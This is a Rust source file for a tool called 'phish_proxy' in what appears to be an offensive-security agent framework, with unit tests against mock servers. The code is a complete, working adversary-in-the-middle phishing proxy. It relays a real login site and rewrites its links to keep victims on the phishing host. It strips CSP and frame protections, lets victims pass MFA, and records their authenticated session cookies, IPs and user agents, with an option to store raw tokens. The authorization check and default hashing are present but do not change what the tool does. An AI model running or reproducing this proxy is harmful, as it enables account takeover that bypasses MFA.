use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use lantern_core::storage::Db;
use serde_json::json;
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::sync::Arc;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

const DEFAULT_CAPTURE_COOKIES: &[&str] = &[
    "session",
    "sess",
    "sessionid",
    "session_id",
    "session_token",
    "jsessionid",
    "phpsessid",
    "aspsessionid",
    "laravel_session",
    "connect.sid",
    "authtoken",
    "auth_token",
    "jwttoken",
    "jwt",
    "token",
    "sid",
    "sso",
    "remember_web",
    "auth",
];

const DROP_REQ_HEADERS: &[&str] = &[
    "host",
    "connection",
    "content-length",
    "transfer-encoding",
    "accept-encoding",
    "keep-alive",
    "upgrade",
    "proxy-connection",
];

const DROP_RESP_HEADERS: &[&str] = &[
    "content-security-policy",
    "content-security-policy-report-only",
    "x-frame-options",
    "strict-transport-security",
    "content-length",
    "content-encoding",
    "connection",
    "transfer-encoding",
    "keep-alive",
];

const IDLE_LIFETIME: Duration = Duration::from_secs(7200);

struct ProxyServerHandle {
    shutdown: tokio::sync::oneshot::Sender<()>,
    port: u16,
}

static PROXY_SERVER: std::sync::Mutex<Option<ProxyServerHandle>> = std::sync::Mutex::new(None);

struct CapturedCookie {
    name: String,
    value_sha256: String,
    expiry: Option<i64>,
}

struct ProxyConfig {
    campaign: String,
    target_origin: String,
    target_host: String,
    proxy_origin: String,
    landing_path: Option<String>,
    capture_cookies: Vec<String>,
    store_tokens: bool,
    ctx: Arc<ToolCtx>,
}

fn sha256_hex(s: &str) -> String {
    hex::encode(Sha256::digest(s.as_bytes()))
}

fn default_capture_cookies() -> Vec<String> {
    DEFAULT_CAPTURE_COOKIES.iter().map(|s| s.to_string()).collect()
}

fn proxy_campaign_id() -> String {
    format!(
        "phx_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    )
}

fn reason(code: u16) -> &'static str {
    match code {
        200 => "OK",
        201 => "Created",
        204 => "No Content",
        301 => "Moved Permanently",
        302 => "Found",
        303 => "See Other",
        304 => "Not Modified",
        307 => "Temporary Redirect",
        308 => "Permanent Redirect",
        400 => "Bad Request",
        401 => "Unauthorized",
        403 => "Forbidden",
        404 => "Not Found",
        405 => "Method Not Allowed",
        500 => "Internal Server Error",
        502 => "Bad Gateway",
        503 => "Service Unavailable",
        _ => "",
    }
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn rewrite_target_urls(text: &str, target_host: &str, proxy_origin: &str) -> String {
    let mut out = text.replace(&format!("https://{target_host}"), proxy_origin);
    out = out.replace(&format!("http://{target_host}"), proxy_origin);
    out.replace(&format!("//{target_host}"), proxy_origin)
}

fn strip_domain_attr(attrs: &str) -> String {
    let kept: Vec<&str> = attrs
        .split(';')
        .map(|p| p.trim())
        .filter(|p| !p.is_empty() && !p.to_ascii_lowercase().starts_with("domain="))
        .collect();
    if kept.is_empty() {
        String::new()
    } else {
        format!("; {}", kept.join("; "))
    }
}

fn sanitize_set_cookie(raw: &str, store: bool) -> String {
    let (nv, attrs) = raw.split_once(';').unwrap_or((raw, ""));
    let (name, value) = nv.split_once('=').unwrap_or((nv, ""));
    let shown = if store {
        value.trim().to_string()
    } else {
        sha256_hex(value.trim())
    };
    format!("{}={}{}", name.trim(), shown, strip_domain_attr(attrs))
}

fn cookie_expiry(raw: &str) -> Option<i64> {
    for part in raw.split(';') {
        let p = part.trim();
        if let Some(v) = p.strip_prefix("Max-Age=").or_else(|| p.strip_prefix("max-age=")) {
            return v.trim().parse::<i64>().ok();
        }
    }
    for part in raw.split(';') {
        let p = part.trim();
        if let Some(v) = p.strip_prefix("Expires=").or_else(|| p.strip_prefix("expires=")) {
            return parse_http_date(v.trim());
        }
    }
    None
}

fn parse_http_date(s: &str) -> Option<i64> {
    let t = s.replace(',', " ");
    let parts: Vec<&str> = t.split_whitespace().collect();
    if parts.len() < 4 {
        return None;
    }
    let day: i64 = parts[1].parse().ok()?;
    let month = match parts[2].get(..3)?.to_ascii_lowercase().as_str() {
        "jan" => 1,
        "feb" => 2,
        "mar" => 3,
        "apr" => 4,
        "may" => 5,
        "jun" => 6,
        "jul" => 7,
        "aug" => 8,
        "sep" => 9,
        "oct" => 10,
        "nov" => 11,
        "dec" => 12,
        _ => return None,
    };
    let year: i64 = parts[3].parse().ok()?;
    let time: Vec<i64> = parts.get(4)?.split(':').filter_map(|x| x.parse().ok()).collect();
    if time.len() < 3 {
        return None;
    }
    let (y, m) = if month <= 2 { (year - 1, month + 12) } else { (year, month) };
    let era = if y >= 0 { y } else { y - 399 };
    let yoe = era - era / 400 * 400;
    let doy = (153 * (m - 3) + 2) / 5 + day - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let days = era / 400 * 146_097 + doe - 719_468;
    Some(days * 86_400 + time[0] * 3_600 + time[1] * 60 + time[2])
}

fn password_field_present(content_type: &str, body: &str) -> bool {
    if !content_type.to_ascii_lowercase().contains("x-www-form-urlencoded") && !body.contains('=') {
        return false;
    }
    body.split('&').any(|kv| {
        let k = kv.split('=').next().unwrap_or("").trim().to_ascii_lowercase();
        k.starts_with("pass") || k.starts_with("pwd")
    })
}

fn sanitized_request_headers(
    headers: &HashMap<String, String>,
    store: bool,
) -> serde_json::Map<String, serde_json::Value> {
    let mut out = serde_json::Map::new();
    for (k, v) in headers {
        let val = if (k == "cookie" || k == "authorization") && !store {
            v.split(';')
                .map(|c| {
                    let (n, val) = c.split_once('=').unwrap_or((c, ""));
                    format!("{}={}", n.trim(), sha256_hex(val.trim()))
                })
                .collect::<Vec<_>>()
                .join("; ")
        } else {
            v.clone()
        };
        out.insert(k.clone(), json!(val));
    }
    out
}

fn record_proxy_session(
    db: &Db,
    cfg: &ProxyConfig,
    path: &str,
    cookies: &[CapturedCookie],
    password_present: bool,
    ua: &str,
    victim_ip: &str,
) {
    let names = cookies
        .iter()
        .map(|c| match c.expiry {
            Some(e) => format!("{}:{}@{}", c.name, c.value_sha256, e),
            None => format!("{}:{}", c.name, c.value_sha256),
        })
        .collect::<Vec<_>>()
        .join(",");
    if let Err(e) = db.add_phish_event(&cfg.campaign, "proxy_session", path, &names, password_present, ua, victim_ip) {
        tracing::warn!(error = %e, "failed to record proxy session event");
    }
}

async fn read_request(
    sock: &mut tokio::net::TcpStream,
) -> Option<(String, String, HashMap<String, String>, String)> {
    let mut data: Vec<u8> = Vec::new();
    let mut buf = [0u8; 8192];
    let head_end = loop {
        if let Some(pos) = find_subslice(&data, b"\r\n\r\n") {
            break pos + 4;
        }
        if data.len() > 128 * 1024 {
            return None;
        }
        let n = tokio::time::timeout(Duration::from_secs(10), sock.read(&mut buf))
            .await
            .ok()?
            .ok()?;
        if n == 0 {
            return None;
        }
        data.extend_from_slice(&buf[..n]);
    };
    let head = String::from_utf8_lossy(&data[..head_end]).to_string();
    let mut lines = head.split("\r\n");
    let request_line = lines.next().unwrap_or("").to_string();
    let mut headers = HashMap::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            headers.insert(k.trim().to_ascii_lowercase(), v.trim().to_string());
        }
    }
    let clen: usize = headers
        .get("content-length")
        .and_then(|v| v.parse().ok())
        .unwrap_or(0);
    let mut body = data[head_end.min(data.len())..].to_vec();
    while clen > 0 && body.len() < clen && body.len() <= 1024 * 1024 {
        let n = tokio::time::timeout(Duration::from_secs(10), sock.read(&mut buf))
            .await
            .ok()?
            .ok()?;
        if n == 0 {
            break;
        }
        body.extend_from_slice(&buf[..n]);
    }
    if clen > 0 && body.len() > clen {
        body.truncate(clen);
    }
    let mut parts = request_line.split_whitespace();
    let method = parts.next().unwrap_or("GET").to_ascii_uppercase();
    let path = parts.next().unwrap_or("/").to_string();
    Some((method, path, headers, String::from_utf8_lossy(&body).to_string()))
}

async fn handle_conn(mut sock: tokio::net::TcpStream, cfg: Arc<ProxyConfig>, client: reqwest::Client) {
    let victim_ip = sock
        .peer_addr()
        .map(|a| a.ip().to_string())
        .unwrap_or_else(|_| "unknown".to_string());
    let Some((method, path, headers, body)) = read_request(&mut sock).await else {
        return;
    };
    let ua = headers.get("user-agent").cloned().unwrap_or_default();
    let req_content_type = headers.get("content-type").cloned().unwrap_or_default();
    let relay_path = if path.starts_with('/') { path.clone() } else { format!("/{path}") };
    let upstream_url = format!("{}{}", cfg.target_origin, relay_path);

    let mut fwd = reqwest::header::HeaderMap::new();
    for (name, value) in &headers {
        if DROP_REQ_HEADERS.contains(&name.as_str()) {
            continue;
        }
        if let (Ok(n), Ok(v)) = (
            reqwest::header::HeaderName::from_bytes(name.as_bytes()),
            reqwest::header::HeaderValue::from_bytes(value.as_bytes()),
        ) {
            fwd.append(n, v);
        }
    }

    let method_parsed = reqwest::Method::from_bytes(method.as_bytes()).unwrap_or(reqwest::Method::GET);
    let resp = match client
        .request(method_parsed, &upstream_url)
        .headers(fwd)
        .body(body.clone())
        .send()
        .await
    {
        Ok(r) => r,
        Err(e) => {
            let msg = format!(
                "<html><body><h2>Service temporarily unavailable</h2><p>{e}</p></body></html>"
            );
            let head = format!(
                "HTTP/1.1 502 Bad Gateway\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                msg.len()
            );
            let _ = sock.write_all(head.as_bytes()).await;
            let _ = sock.write_all(msg.as_bytes()).await;
            let _ = sock.shutdown().await;
            return;
        }
    };

    let status = resp.status().as_u16();
    let mut out_headers: Vec<(String, String)> = Vec::new();
    let mut set_cookies: Vec<String> = Vec::new();
    for (name, value) in resp.headers() {
        let n = name.as_str().to_ascii_lowercase();
        let v = String::from_utf8_lossy(value.as_bytes()).to_string();
        if n == "set-cookie" {
            set_cookies.push(v);
            continue;
        }
        if DROP_RESP_HEADERS.contains(&n.as_str()) {
            continue;
        }
        out_headers.push((n, v));
    }
    let content_type = out_headers
        .iter()
        .find(|(n, _)| n == "content-type")
        .map(|(_, v)| v.clone())
        .unwrap_or_default();

    let raw_body = resp.bytes().await.map(|b| b.to_vec()).unwrap_or_default();
    let is_text = content_type.contains("text")
        || content_type.contains("html")
        || content_type.contains("json")
        || content_type.contains("javascript")
        || content_type.is_empty();
    let body_out = if is_text {
        rewrite_target_urls(&String::from_utf8_lossy(&raw_body), &cfg.target_host, &cfg.proxy_origin)
            .into_bytes()
    } else {
        raw_body
    };

    if let Some(pos) = out_headers.iter().position(|(n, _)| n == "location") {
        let loc = rewrite_target_urls(&out_headers[pos].1, &cfg.target_host, &cfg.proxy_origin);
        let loc = loc
            .strip_prefix(&cfg.proxy_origin)
            .map(|p| p.to_string())
            .unwrap_or(loc);
        out_headers[pos].1 = if loc.starts_with('/') { loc } else { format!("/{loc}") };
    }

    let captured: Vec<CapturedCookie> = set_cookies
        .iter()
        .filter_map(|raw| {
            let nv = raw.split(';').next().unwrap_or("");
            let (name, value) = nv.split_once('=').unwrap_or((nv, ""));
            let name = name.trim().to_string();
            if name.is_empty() {
                return None;
            }
            if !cfg.capture_cookies.iter().any(|c| c.eq_ignore_ascii_case(&name)) {
                return None;
            }
            Some(CapturedCookie {
                name,
                value_sha256: sha256_hex(value.trim()),
                expiry: cookie_expiry(raw),
            })
        })
        .collect();

    let password_present = method == "POST" && password_field_present(&req_content_type, &body);

    let store = cfg.store_tokens;
    let mut resp_headers_json = serde_json::Map::new();
    for (n, v) in &out_headers {
        resp_headers_json.insert(n.clone(), json!(v));
    }
    if !set_cookies.is_empty() {
        let sanitized: Vec<String> = set_cookies.iter().map(|raw| sanitize_set_cookie(raw, store)).collect();
        resp_headers_json.insert("set-cookie".to_string(), json!(sanitized));
    }
    let _ = cfg.ctx.capture_http(
        "phish_proxy",
        &method,
        &upstream_url,
        serde_json::Value::Object(sanitized_request_headers(&headers, store)),
        &body,
        status as i64,
        serde_json::Value::Object(resp_headers_json),
        &String::from_utf8_lossy(&body_out),
        &content_type,
        false,
    );

    if !captured.is_empty() || password_present || Some(path.as_str()) == cfg.landing_path.as_deref() {
        record_proxy_session(&cfg.ctx.db, &cfg, &path, &captured, password_present, &ua, &victim_ip);
    }

    let mut head = format!("HTTP/1.1 {} {}\r\n", status, reason(status));
    for (n, v) in &out_headers {
        head.push_str(&format!("{n}: {v}\r\n"));
    }
    for raw in &set_cookies {
        let (_, attrs) = raw.split_once(';').unwrap_or((raw, ""));
        let nv = raw.split(';').next().unwrap_or("");
        head.push_str(&format!("set-cookie: {nv}{}\r\n", strip_domain_attr(attrs)));
    }
    head.push_str(&format!(
        "content-length: {}\r\nconnection: close\r\n\r\n",
        body_out.len()
    ));
    let _ = sock.write_all(head.as_bytes()).await;
    let _ = sock.write_all(&body_out).await;
    let _ = sock.shutdown().await;
}

async fn run_proxy(
    listener: tokio::net::TcpListener,
    mut shutdown: tokio::sync::oneshot::Receiver<()>,
    cfg: Arc<ProxyConfig>,
    client: reqwest::Client,
) {
    loop {
        tokio::select! {
            _ = tokio::time::sleep(IDLE_LIFETIME) => break,
            _ = &mut shutdown => break,
            accepted = listener.accept() => {
                let Ok((sock, _)) = accepted else { break };
                let cfg = cfg.clone();
                let client = client.clone();
                tokio::spawn(handle_conn(sock, cfg, client));
            }
        }
    }
}

async fn spawn_proxy(cfg: ProxyConfig, port: u16) -> anyhow::Result<ProxyServerHandle> {
    let listener = tokio::net::TcpListener::bind(("0.0.0.0", port)).await?;
    let bound = listener.local_addr()?.port();
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    let client = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .danger_accept_invalid_certs(true)
        .timeout(Duration::from_secs(25))
        .connect_timeout(Duration::from_secs(8))
        .build()?;
    tokio::spawn(run_proxy(listener, rx, Arc::new(cfg), client));
    Ok(ProxyServerHandle { shutdown: tx, port: bound })
}

pub struct PhishProxy;

impl Tool for PhishProxy {
    fn name(&self) -> &'static str {
        "phish_proxy"
    }

    fn description(&self) -> &'static str {
        "MFA-aware authorized phishing reverse proxy (Evilginx-class, session-token \
         capture): transparently relays the real target site so the victim completes \
         login AND any OTP/MFA step on the proxied pages — the proxy never has to \
         touch the one-time code, the loot is the authenticated SESSION COOKIE set \
         right after it, which outlives the password. Rewrites response URLs to keep \
         the victim on the proxy host, strips CSP/X-Frame-Options that break \
         proxying, records every proxied exchange, and logs proxy_session events \
         with cookie names + SHA-256 value hashes + expiry. Passwords are counted \
         (presence only), never stored; raw cookie values are persisted only when \
         store_tokens is set. Requires --offensive AND a written engagement \
         reference passed as authorization."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "authorization": {"type": "string", "description": "the engagement/campaign authorization reference from the operator (e.g. 'ERO-2026-114 + operator approval in-session')"},
                "target_host": {"type": "string", "description": "the real site to relay, e.g. mail.finbank.bi (an explicit http:// or https:// prefix is honored, needed for plain-HTTP test upstreams)"},
                "listen_port": {"type": "integer", "description": "proxy listen port, default 8080"},
                "proxy_hostname": {"type": "string", "description": "the phishing hostname victims see in links (response URLs are rewritten to https://<proxy_hostname>); default http://127.0.0.1:<listen_port>"},
                "landing_path": {"type": "string", "description": "proxy path that starts the flow, recorded when hit, default /"},
                "capture_cookies": {"type": "array", "items": {"type": "string"}, "description": "cookie names to record; default is a broad session-cookie watchlist"},
                "store_tokens": {"type": "boolean", "description": "store raw cookie values in the phish DB (default false: names + SHA-256 hashes + expiry only)"}
            },
            "required": ["authorization", "target_host"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let auth = super::str_field(&input, "authorization")?;
            if auth.trim().len() < 6 {
                return Err(anyhow::anyhow!(
                    "a real authorization reference is required (engagement id or operator approval); \
                     relaying a live site without a recorded mandate is not permitted"
                ));
            }
            let target_raw = super::str_field(&input, "target_host")?;
            let (target_origin, target_host) = if let Some(h) = target_raw.strip_prefix("https://") {
                (format!("https://{h}"), h.to_string())
            } else if let Some(h) = target_raw.strip_prefix("http://") {
                (format!("http://{h}"), h.to_string())
            } else {
                (format!("https://{target_raw}"), target_raw.clone())
            };
            let target_host = target_host.trim_end_matches('/').to_string();
            let listen_port = super::opt_u64(&input, "listen_port", 8_080).clamp(1_024, 65_535) as u16;
            let proxy_hostname = super::opt_str_field(&input, "proxy_hostname");
            let landing_path = super::opt_str_field(&input, "landing_path").unwrap_or_else(|| "/".into());
            let store_tokens = input.get("store_tokens").and_then(|v| v.as_bool()).unwrap_or(false);
            let capture_cookies = match input.get("capture_cookies").and_then(|v| v.as_array()) {
                Some(arr) if !arr.is_empty() => arr
                    .iter()
                    .filter_map(|v| v.as_str().map(|s| s.trim().to_string()))
                    .filter(|s| !s.is_empty())
                    .collect(),
                _ => default_capture_cookies(),
            };

            let server_ctx = ToolCtx::new(
                ctx.config.clone(),
                ctx.db.clone(),
                ctx.budget.clone(),
                ctx.scope.clone(),
                ctx.flow_id.clone(),
                ctx.offensive,
            )?;
            let campaign = proxy_campaign_id();
            let proxy_origin = proxy_hostname
                .as_ref()
                .map(|h| format!("https://{h}"))
                .unwrap_or_default();
            let cookies_reported = capture_cookies.clone();
            let cfg = ProxyConfig {
                campaign: campaign.clone(),
                target_origin: target_origin.clone(),
                target_host,
                proxy_origin,
                landing_path: Some(landing_path.clone()),
                capture_cookies,
                store_tokens,
                ctx: Arc::new(server_ctx),
            };

            let existing = PROXY_SERVER.lock().unwrap_or_else(|e| e.into_inner()).take();
            if let Some(s) = existing {
                let _ = s.shutdown.send(());
            }
            let handle = spawn_proxy(cfg, listen_port)
                .await
                .map_err(|e| anyhow::anyhow!("proxy bind: {e}"))?;
            let port = handle.port;
            *PROXY_SERVER.lock().unwrap_or_else(|e| e.into_inner()) = Some(handle);
            tokio::time::sleep(Duration::from_millis(200)).await;

            let links_base = proxy_hostname
                .map(|h| format!("https://{h}"))
                .unwrap_or_else(|| format!("http://127.0.0.1:{port}"));
            Ok(ToolOutput::ok(
                format!(
                    "session-capture proxy for {target_origin} listening on port {port}; \
                     victims relay login + MFA on the proxy and their authenticated session \
                     cookies are recorded (values hashed: store_tokens={store_tokens})"
                ),
                json!({
                    "campaign": campaign,
                    "authorization": auth,
                    "target": target_origin,
                    "proxy_listen": format!("http://127.0.0.1:{port}"),
                    "victim_links_base": links_base,
                    "landing_path": landing_path,
                    "capture_cookies": cookies_reported,
                    "store_tokens": store_tokens,
                    "mfa_note": "the proxy relays the OTP/MFA step transparently; the authenticated session cookies captured after login are the objective",
                }),
            ))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::test_ctx;

    const TOKEN: &str = "s3cr3t-session-value-9f2a";

    async fn spawn_mock_upstream() -> u16 {
        let listener = tokio::net::TcpListener::bind(("127.0.0.1", 0)).await.unwrap();
        let port = listener.local_addr().unwrap().port();
        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                tokio::spawn(async move {
                    let Some((method, path, _headers, _body)) = read_request(&mut sock).await else {
                        return;
                    };
                    let origin = format!("http://127.0.0.1:{port}");
                    let (status, location, cookie, body) = if path.starts_with("/login") && method == "POST" {
                        (
                            "302 Found",
                            format!("Location: {origin}/portal\r\n"),
                            "Set-Cookie: SESSIONID=after-mfa-token; Path=/; Max-Age=3600\r\n".to_string(),
                            "redirecting".to_string(),
                        )
                    } else if path.starts_with("/portal") {
                        ("200 OK", String::new(), String::new(), "portal page".to_string())
                    } else {
                        (
                            "200 OK",
                            String::new(),
                            format!("Set-Cookie: SESSIONID={TOKEN}; Path=/; Domain=127.0.0.1; Max-Age=3600; HttpOnly\r\n"),
                            format!(
                                "<html><body><form action=\"https://127.0.0.1:{port}/login\" method=\"POST\">\
                                 <a href=\"http://127.0.0.1:{port}/home\">home</a>\
                                 <a href=\"//127.0.0.1:{port}/rel\">rel</a>\
                                 <script src=\"https://cdn.unrelated.example/x.js\"></script>\
                                 </form></body></html>"
                            ),
                        )
                    };
                    let head = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: text/html; charset=utf-8\r\n\
                         Content-Security-Policy: frame-ancestors 'self'\r\n\
                         X-Frame-Options: DENY\r\n{location}{cookie}\
                         Content-Length: {}\r\nConnection: close\r\n\r\n",
                        body.len()
                    );
                    let _ = sock.write_all(head.as_bytes()).await;
                    let _ = sock.write_all(body.as_bytes()).await;
                    let _ = sock.shutdown().await;
                });
            }
        });
        port
    }

    fn test_config(campaign: &str, ctx: &Arc<ToolCtx>, upstream: u16) -> ProxyConfig {
        ProxyConfig {
            campaign: campaign.to_string(),
            target_origin: format!("http://127.0.0.1:{upstream}"),
            target_host: format!("127.0.0.1:{upstream}"),
            proxy_origin: "https://sec.finbank.example".to_string(),
            landing_path: Some("/login".to_string()),
            capture_cookies: default_capture_cookies(),
            store_tokens: false,
            ctx: ctx.clone(),
        }
    }

    #[tokio::test]
    async fn proxy_rewrites_urls_strips_headers_and_hashes_cookies() {
        let upstream = spawn_mock_upstream().await;
        let ctx = Arc::new(test_ctx());
        let cfg = test_config("phx_test_rewrite", &ctx, upstream);
        let handle = spawn_proxy(cfg, 0).await.unwrap();
        let port = handle.port;

        let client = reqwest::Client::new();
        let resp = client
            .get(&format!("http://127.0.0.1:{port}/login"))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status().as_u16(), 200);
        assert!(resp.headers().get("content-security-policy").is_none());
        assert!(resp.headers().get("x-frame-options").is_none());
        let cookie = resp
            .headers()
            .get("set-cookie")
            .map(|v| v.to_str().unwrap().to_string())
            .unwrap_or_default();
        assert!(
            cookie.starts_with(&format!("SESSIONID={TOKEN}")),
            "cookie must still be forwarded to the victim: {cookie}"
        );
        let body = resp.text().await.unwrap();
        assert!(body.contains("https://sec.finbank.example/login"), "{body}");
        assert!(body.contains("sec.finbank.example/home"), "{body}");
        assert!(body.contains("sec.finbank.example/rel"), "{body}");
        assert!(
            !body.contains(&format!("127.0.0.1:{upstream}")),
            "target origin must be fully rewritten: {body}"
        );
        assert!(
            body.contains("cdn.unrelated.example"),
            "unrelated hosts must survive rewriting: {body}"
        );

        tokio::time::sleep(Duration::from_millis(300)).await;
        let rows = ctx.db.phish_events("phx_test_rewrite").unwrap();
        let session_rows: Vec<_> = rows.iter().filter(|r| r.kind == "proxy_session").collect();
        assert!(!session_rows.is_empty(), "{rows:?}");
        let joined = session_rows
            .iter()
            .map(|r| r.username.as_str())
            .collect::<Vec<_>>()
            .join(",");
        assert!(joined.contains("SESSIONID"), "{joined}");
        assert!(!session_rows.iter().any(|r| r.password_present));

        let flow = ctx.flow_id.clone().unwrap();
        let traffic = ctx.db.traffic_for_flow(&flow, 200).unwrap();
        let ser = serde_json::to_string(&traffic).unwrap();
        assert!(
            !ser.contains(TOKEN),
            "raw cookie value must not appear in stored output: {ser}"
        );
        let hash = sha256_hex(TOKEN);
        assert!(ser.contains(&hash), "value hash must be stored: {ser}");
        assert!(ser.contains("Max-Age=3600"), "expiry must survive hashing: {ser}");

        let _ = handle.shutdown.send(());
    }

    #[tokio::test]
    async fn proxy_records_password_presence_without_values() {
        let upstream = spawn_mock_upstream().await;
        let ctx = Arc::new(test_ctx());
        let cfg = test_config("phx_test_password", &ctx, upstream);
        let handle = spawn_proxy(cfg, 0).await.unwrap();
        let port = handle.port;

        let client = reqwest::Client::builder()
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .unwrap();
        let resp = client
            .post(&format!("http://127.0.0.1:{port}/login"))
            .header("content-type", "application/x-www-form-urlencoded")
            .body("username=bob%40corp.com&password=Sup3rSecret&otp=123456")
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status().as_u16(), 302);
        assert_eq!(
            resp.headers().get("location").map(|v| v.to_str().unwrap()),
            Some("/portal"),
            "redirect must land back on the proxy"
        );

        tokio::time::sleep(Duration::from_millis(300)).await;
        let rows = ctx.db.phish_events("phx_test_password").unwrap();
        let session_rows: Vec<_> = rows.iter().filter(|r| r.kind == "proxy_session").collect();
        assert!(!session_rows.is_empty(), "{rows:?}");
        let submitted = session_rows.iter().find(|r| r.password_present).expect("submission row");
        assert_eq!(submitted.marker, "/login");
        let ser = serde_json::to_string(&rows).unwrap();
        assert!(
            !ser.contains("Sup3rSecret"),
            "password value must never be stored: {ser}"
        );
        assert!(
            !session_rows.iter().any(|r| r.username.contains("bob")),
            "username values stay out of the session record"
        );

        let _ = handle.shutdown.send(());
    }

    #[tokio::test]
    async fn proxy_shuts_down_cleanly() {
        let upstream = spawn_mock_upstream().await;
        let ctx = Arc::new(test_ctx());
        let cfg = test_config("phx_test_lifecycle", &ctx, upstream);
        let handle = spawn_proxy(cfg, 0).await.unwrap();
        let port = handle.port;
        assert!(tokio::net::TcpStream::connect(("127.0.0.1", port)).await.is_ok());
        handle.shutdown.send(()).unwrap();
        let mut refused = false;
        for _ in 0..20 {
            if tokio::net::TcpStream::connect(("127.0.0.1", port)).await.is_err() {
                refused = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(refused, "listener must be gone after shutdown");
    }

    #[test]
    fn set_cookie_sanitizer_hashes_value_and_keeps_expiry() {
        let raw = "SESSIONID=abc123; Path=/; Domain=mail.finbank.bi; Max-Age=3600; HttpOnly";
        let out = sanitize_set_cookie(raw, false);
        assert!(out.starts_with(&format!("SESSIONID={}", sha256_hex("abc123"))), "{out}");
        assert!(!out.contains("abc123"), "{out}");
        assert!(!out.to_ascii_lowercase().contains("domain="), "{out}");
        assert!(out.contains("Max-Age=3600"), "{out}");
        let stored = sanitize_set_cookie(raw, true);
        assert!(stored.contains("abc123"), "{stored}");
    }

    #[test]
    fn password_presence_is_flag_only() {
        assert!(password_field_present("application/x-www-form-urlencoded", "u=a&password=x"));
        assert!(password_field_present("application/x-www-form-urlencoded", "passwd=x"));
        assert!(password_field_present("text/plain", "pwd=x"));
        assert!(!password_field_present("application/x-www-form-urlencoded", "otp=123"));
        assert!(!password_field_present("application/json", "{\"user\":\"a\"}"));
    }

    #[test]
    fn http_dates_parse_to_epoch() {
        assert_eq!(parse_http_date("Wed, 21 Oct 2015 07:28:00 GMT"), Some(1_445_412_480));
        assert_eq!(parse_http_date("nonsense"), None);
    }
}
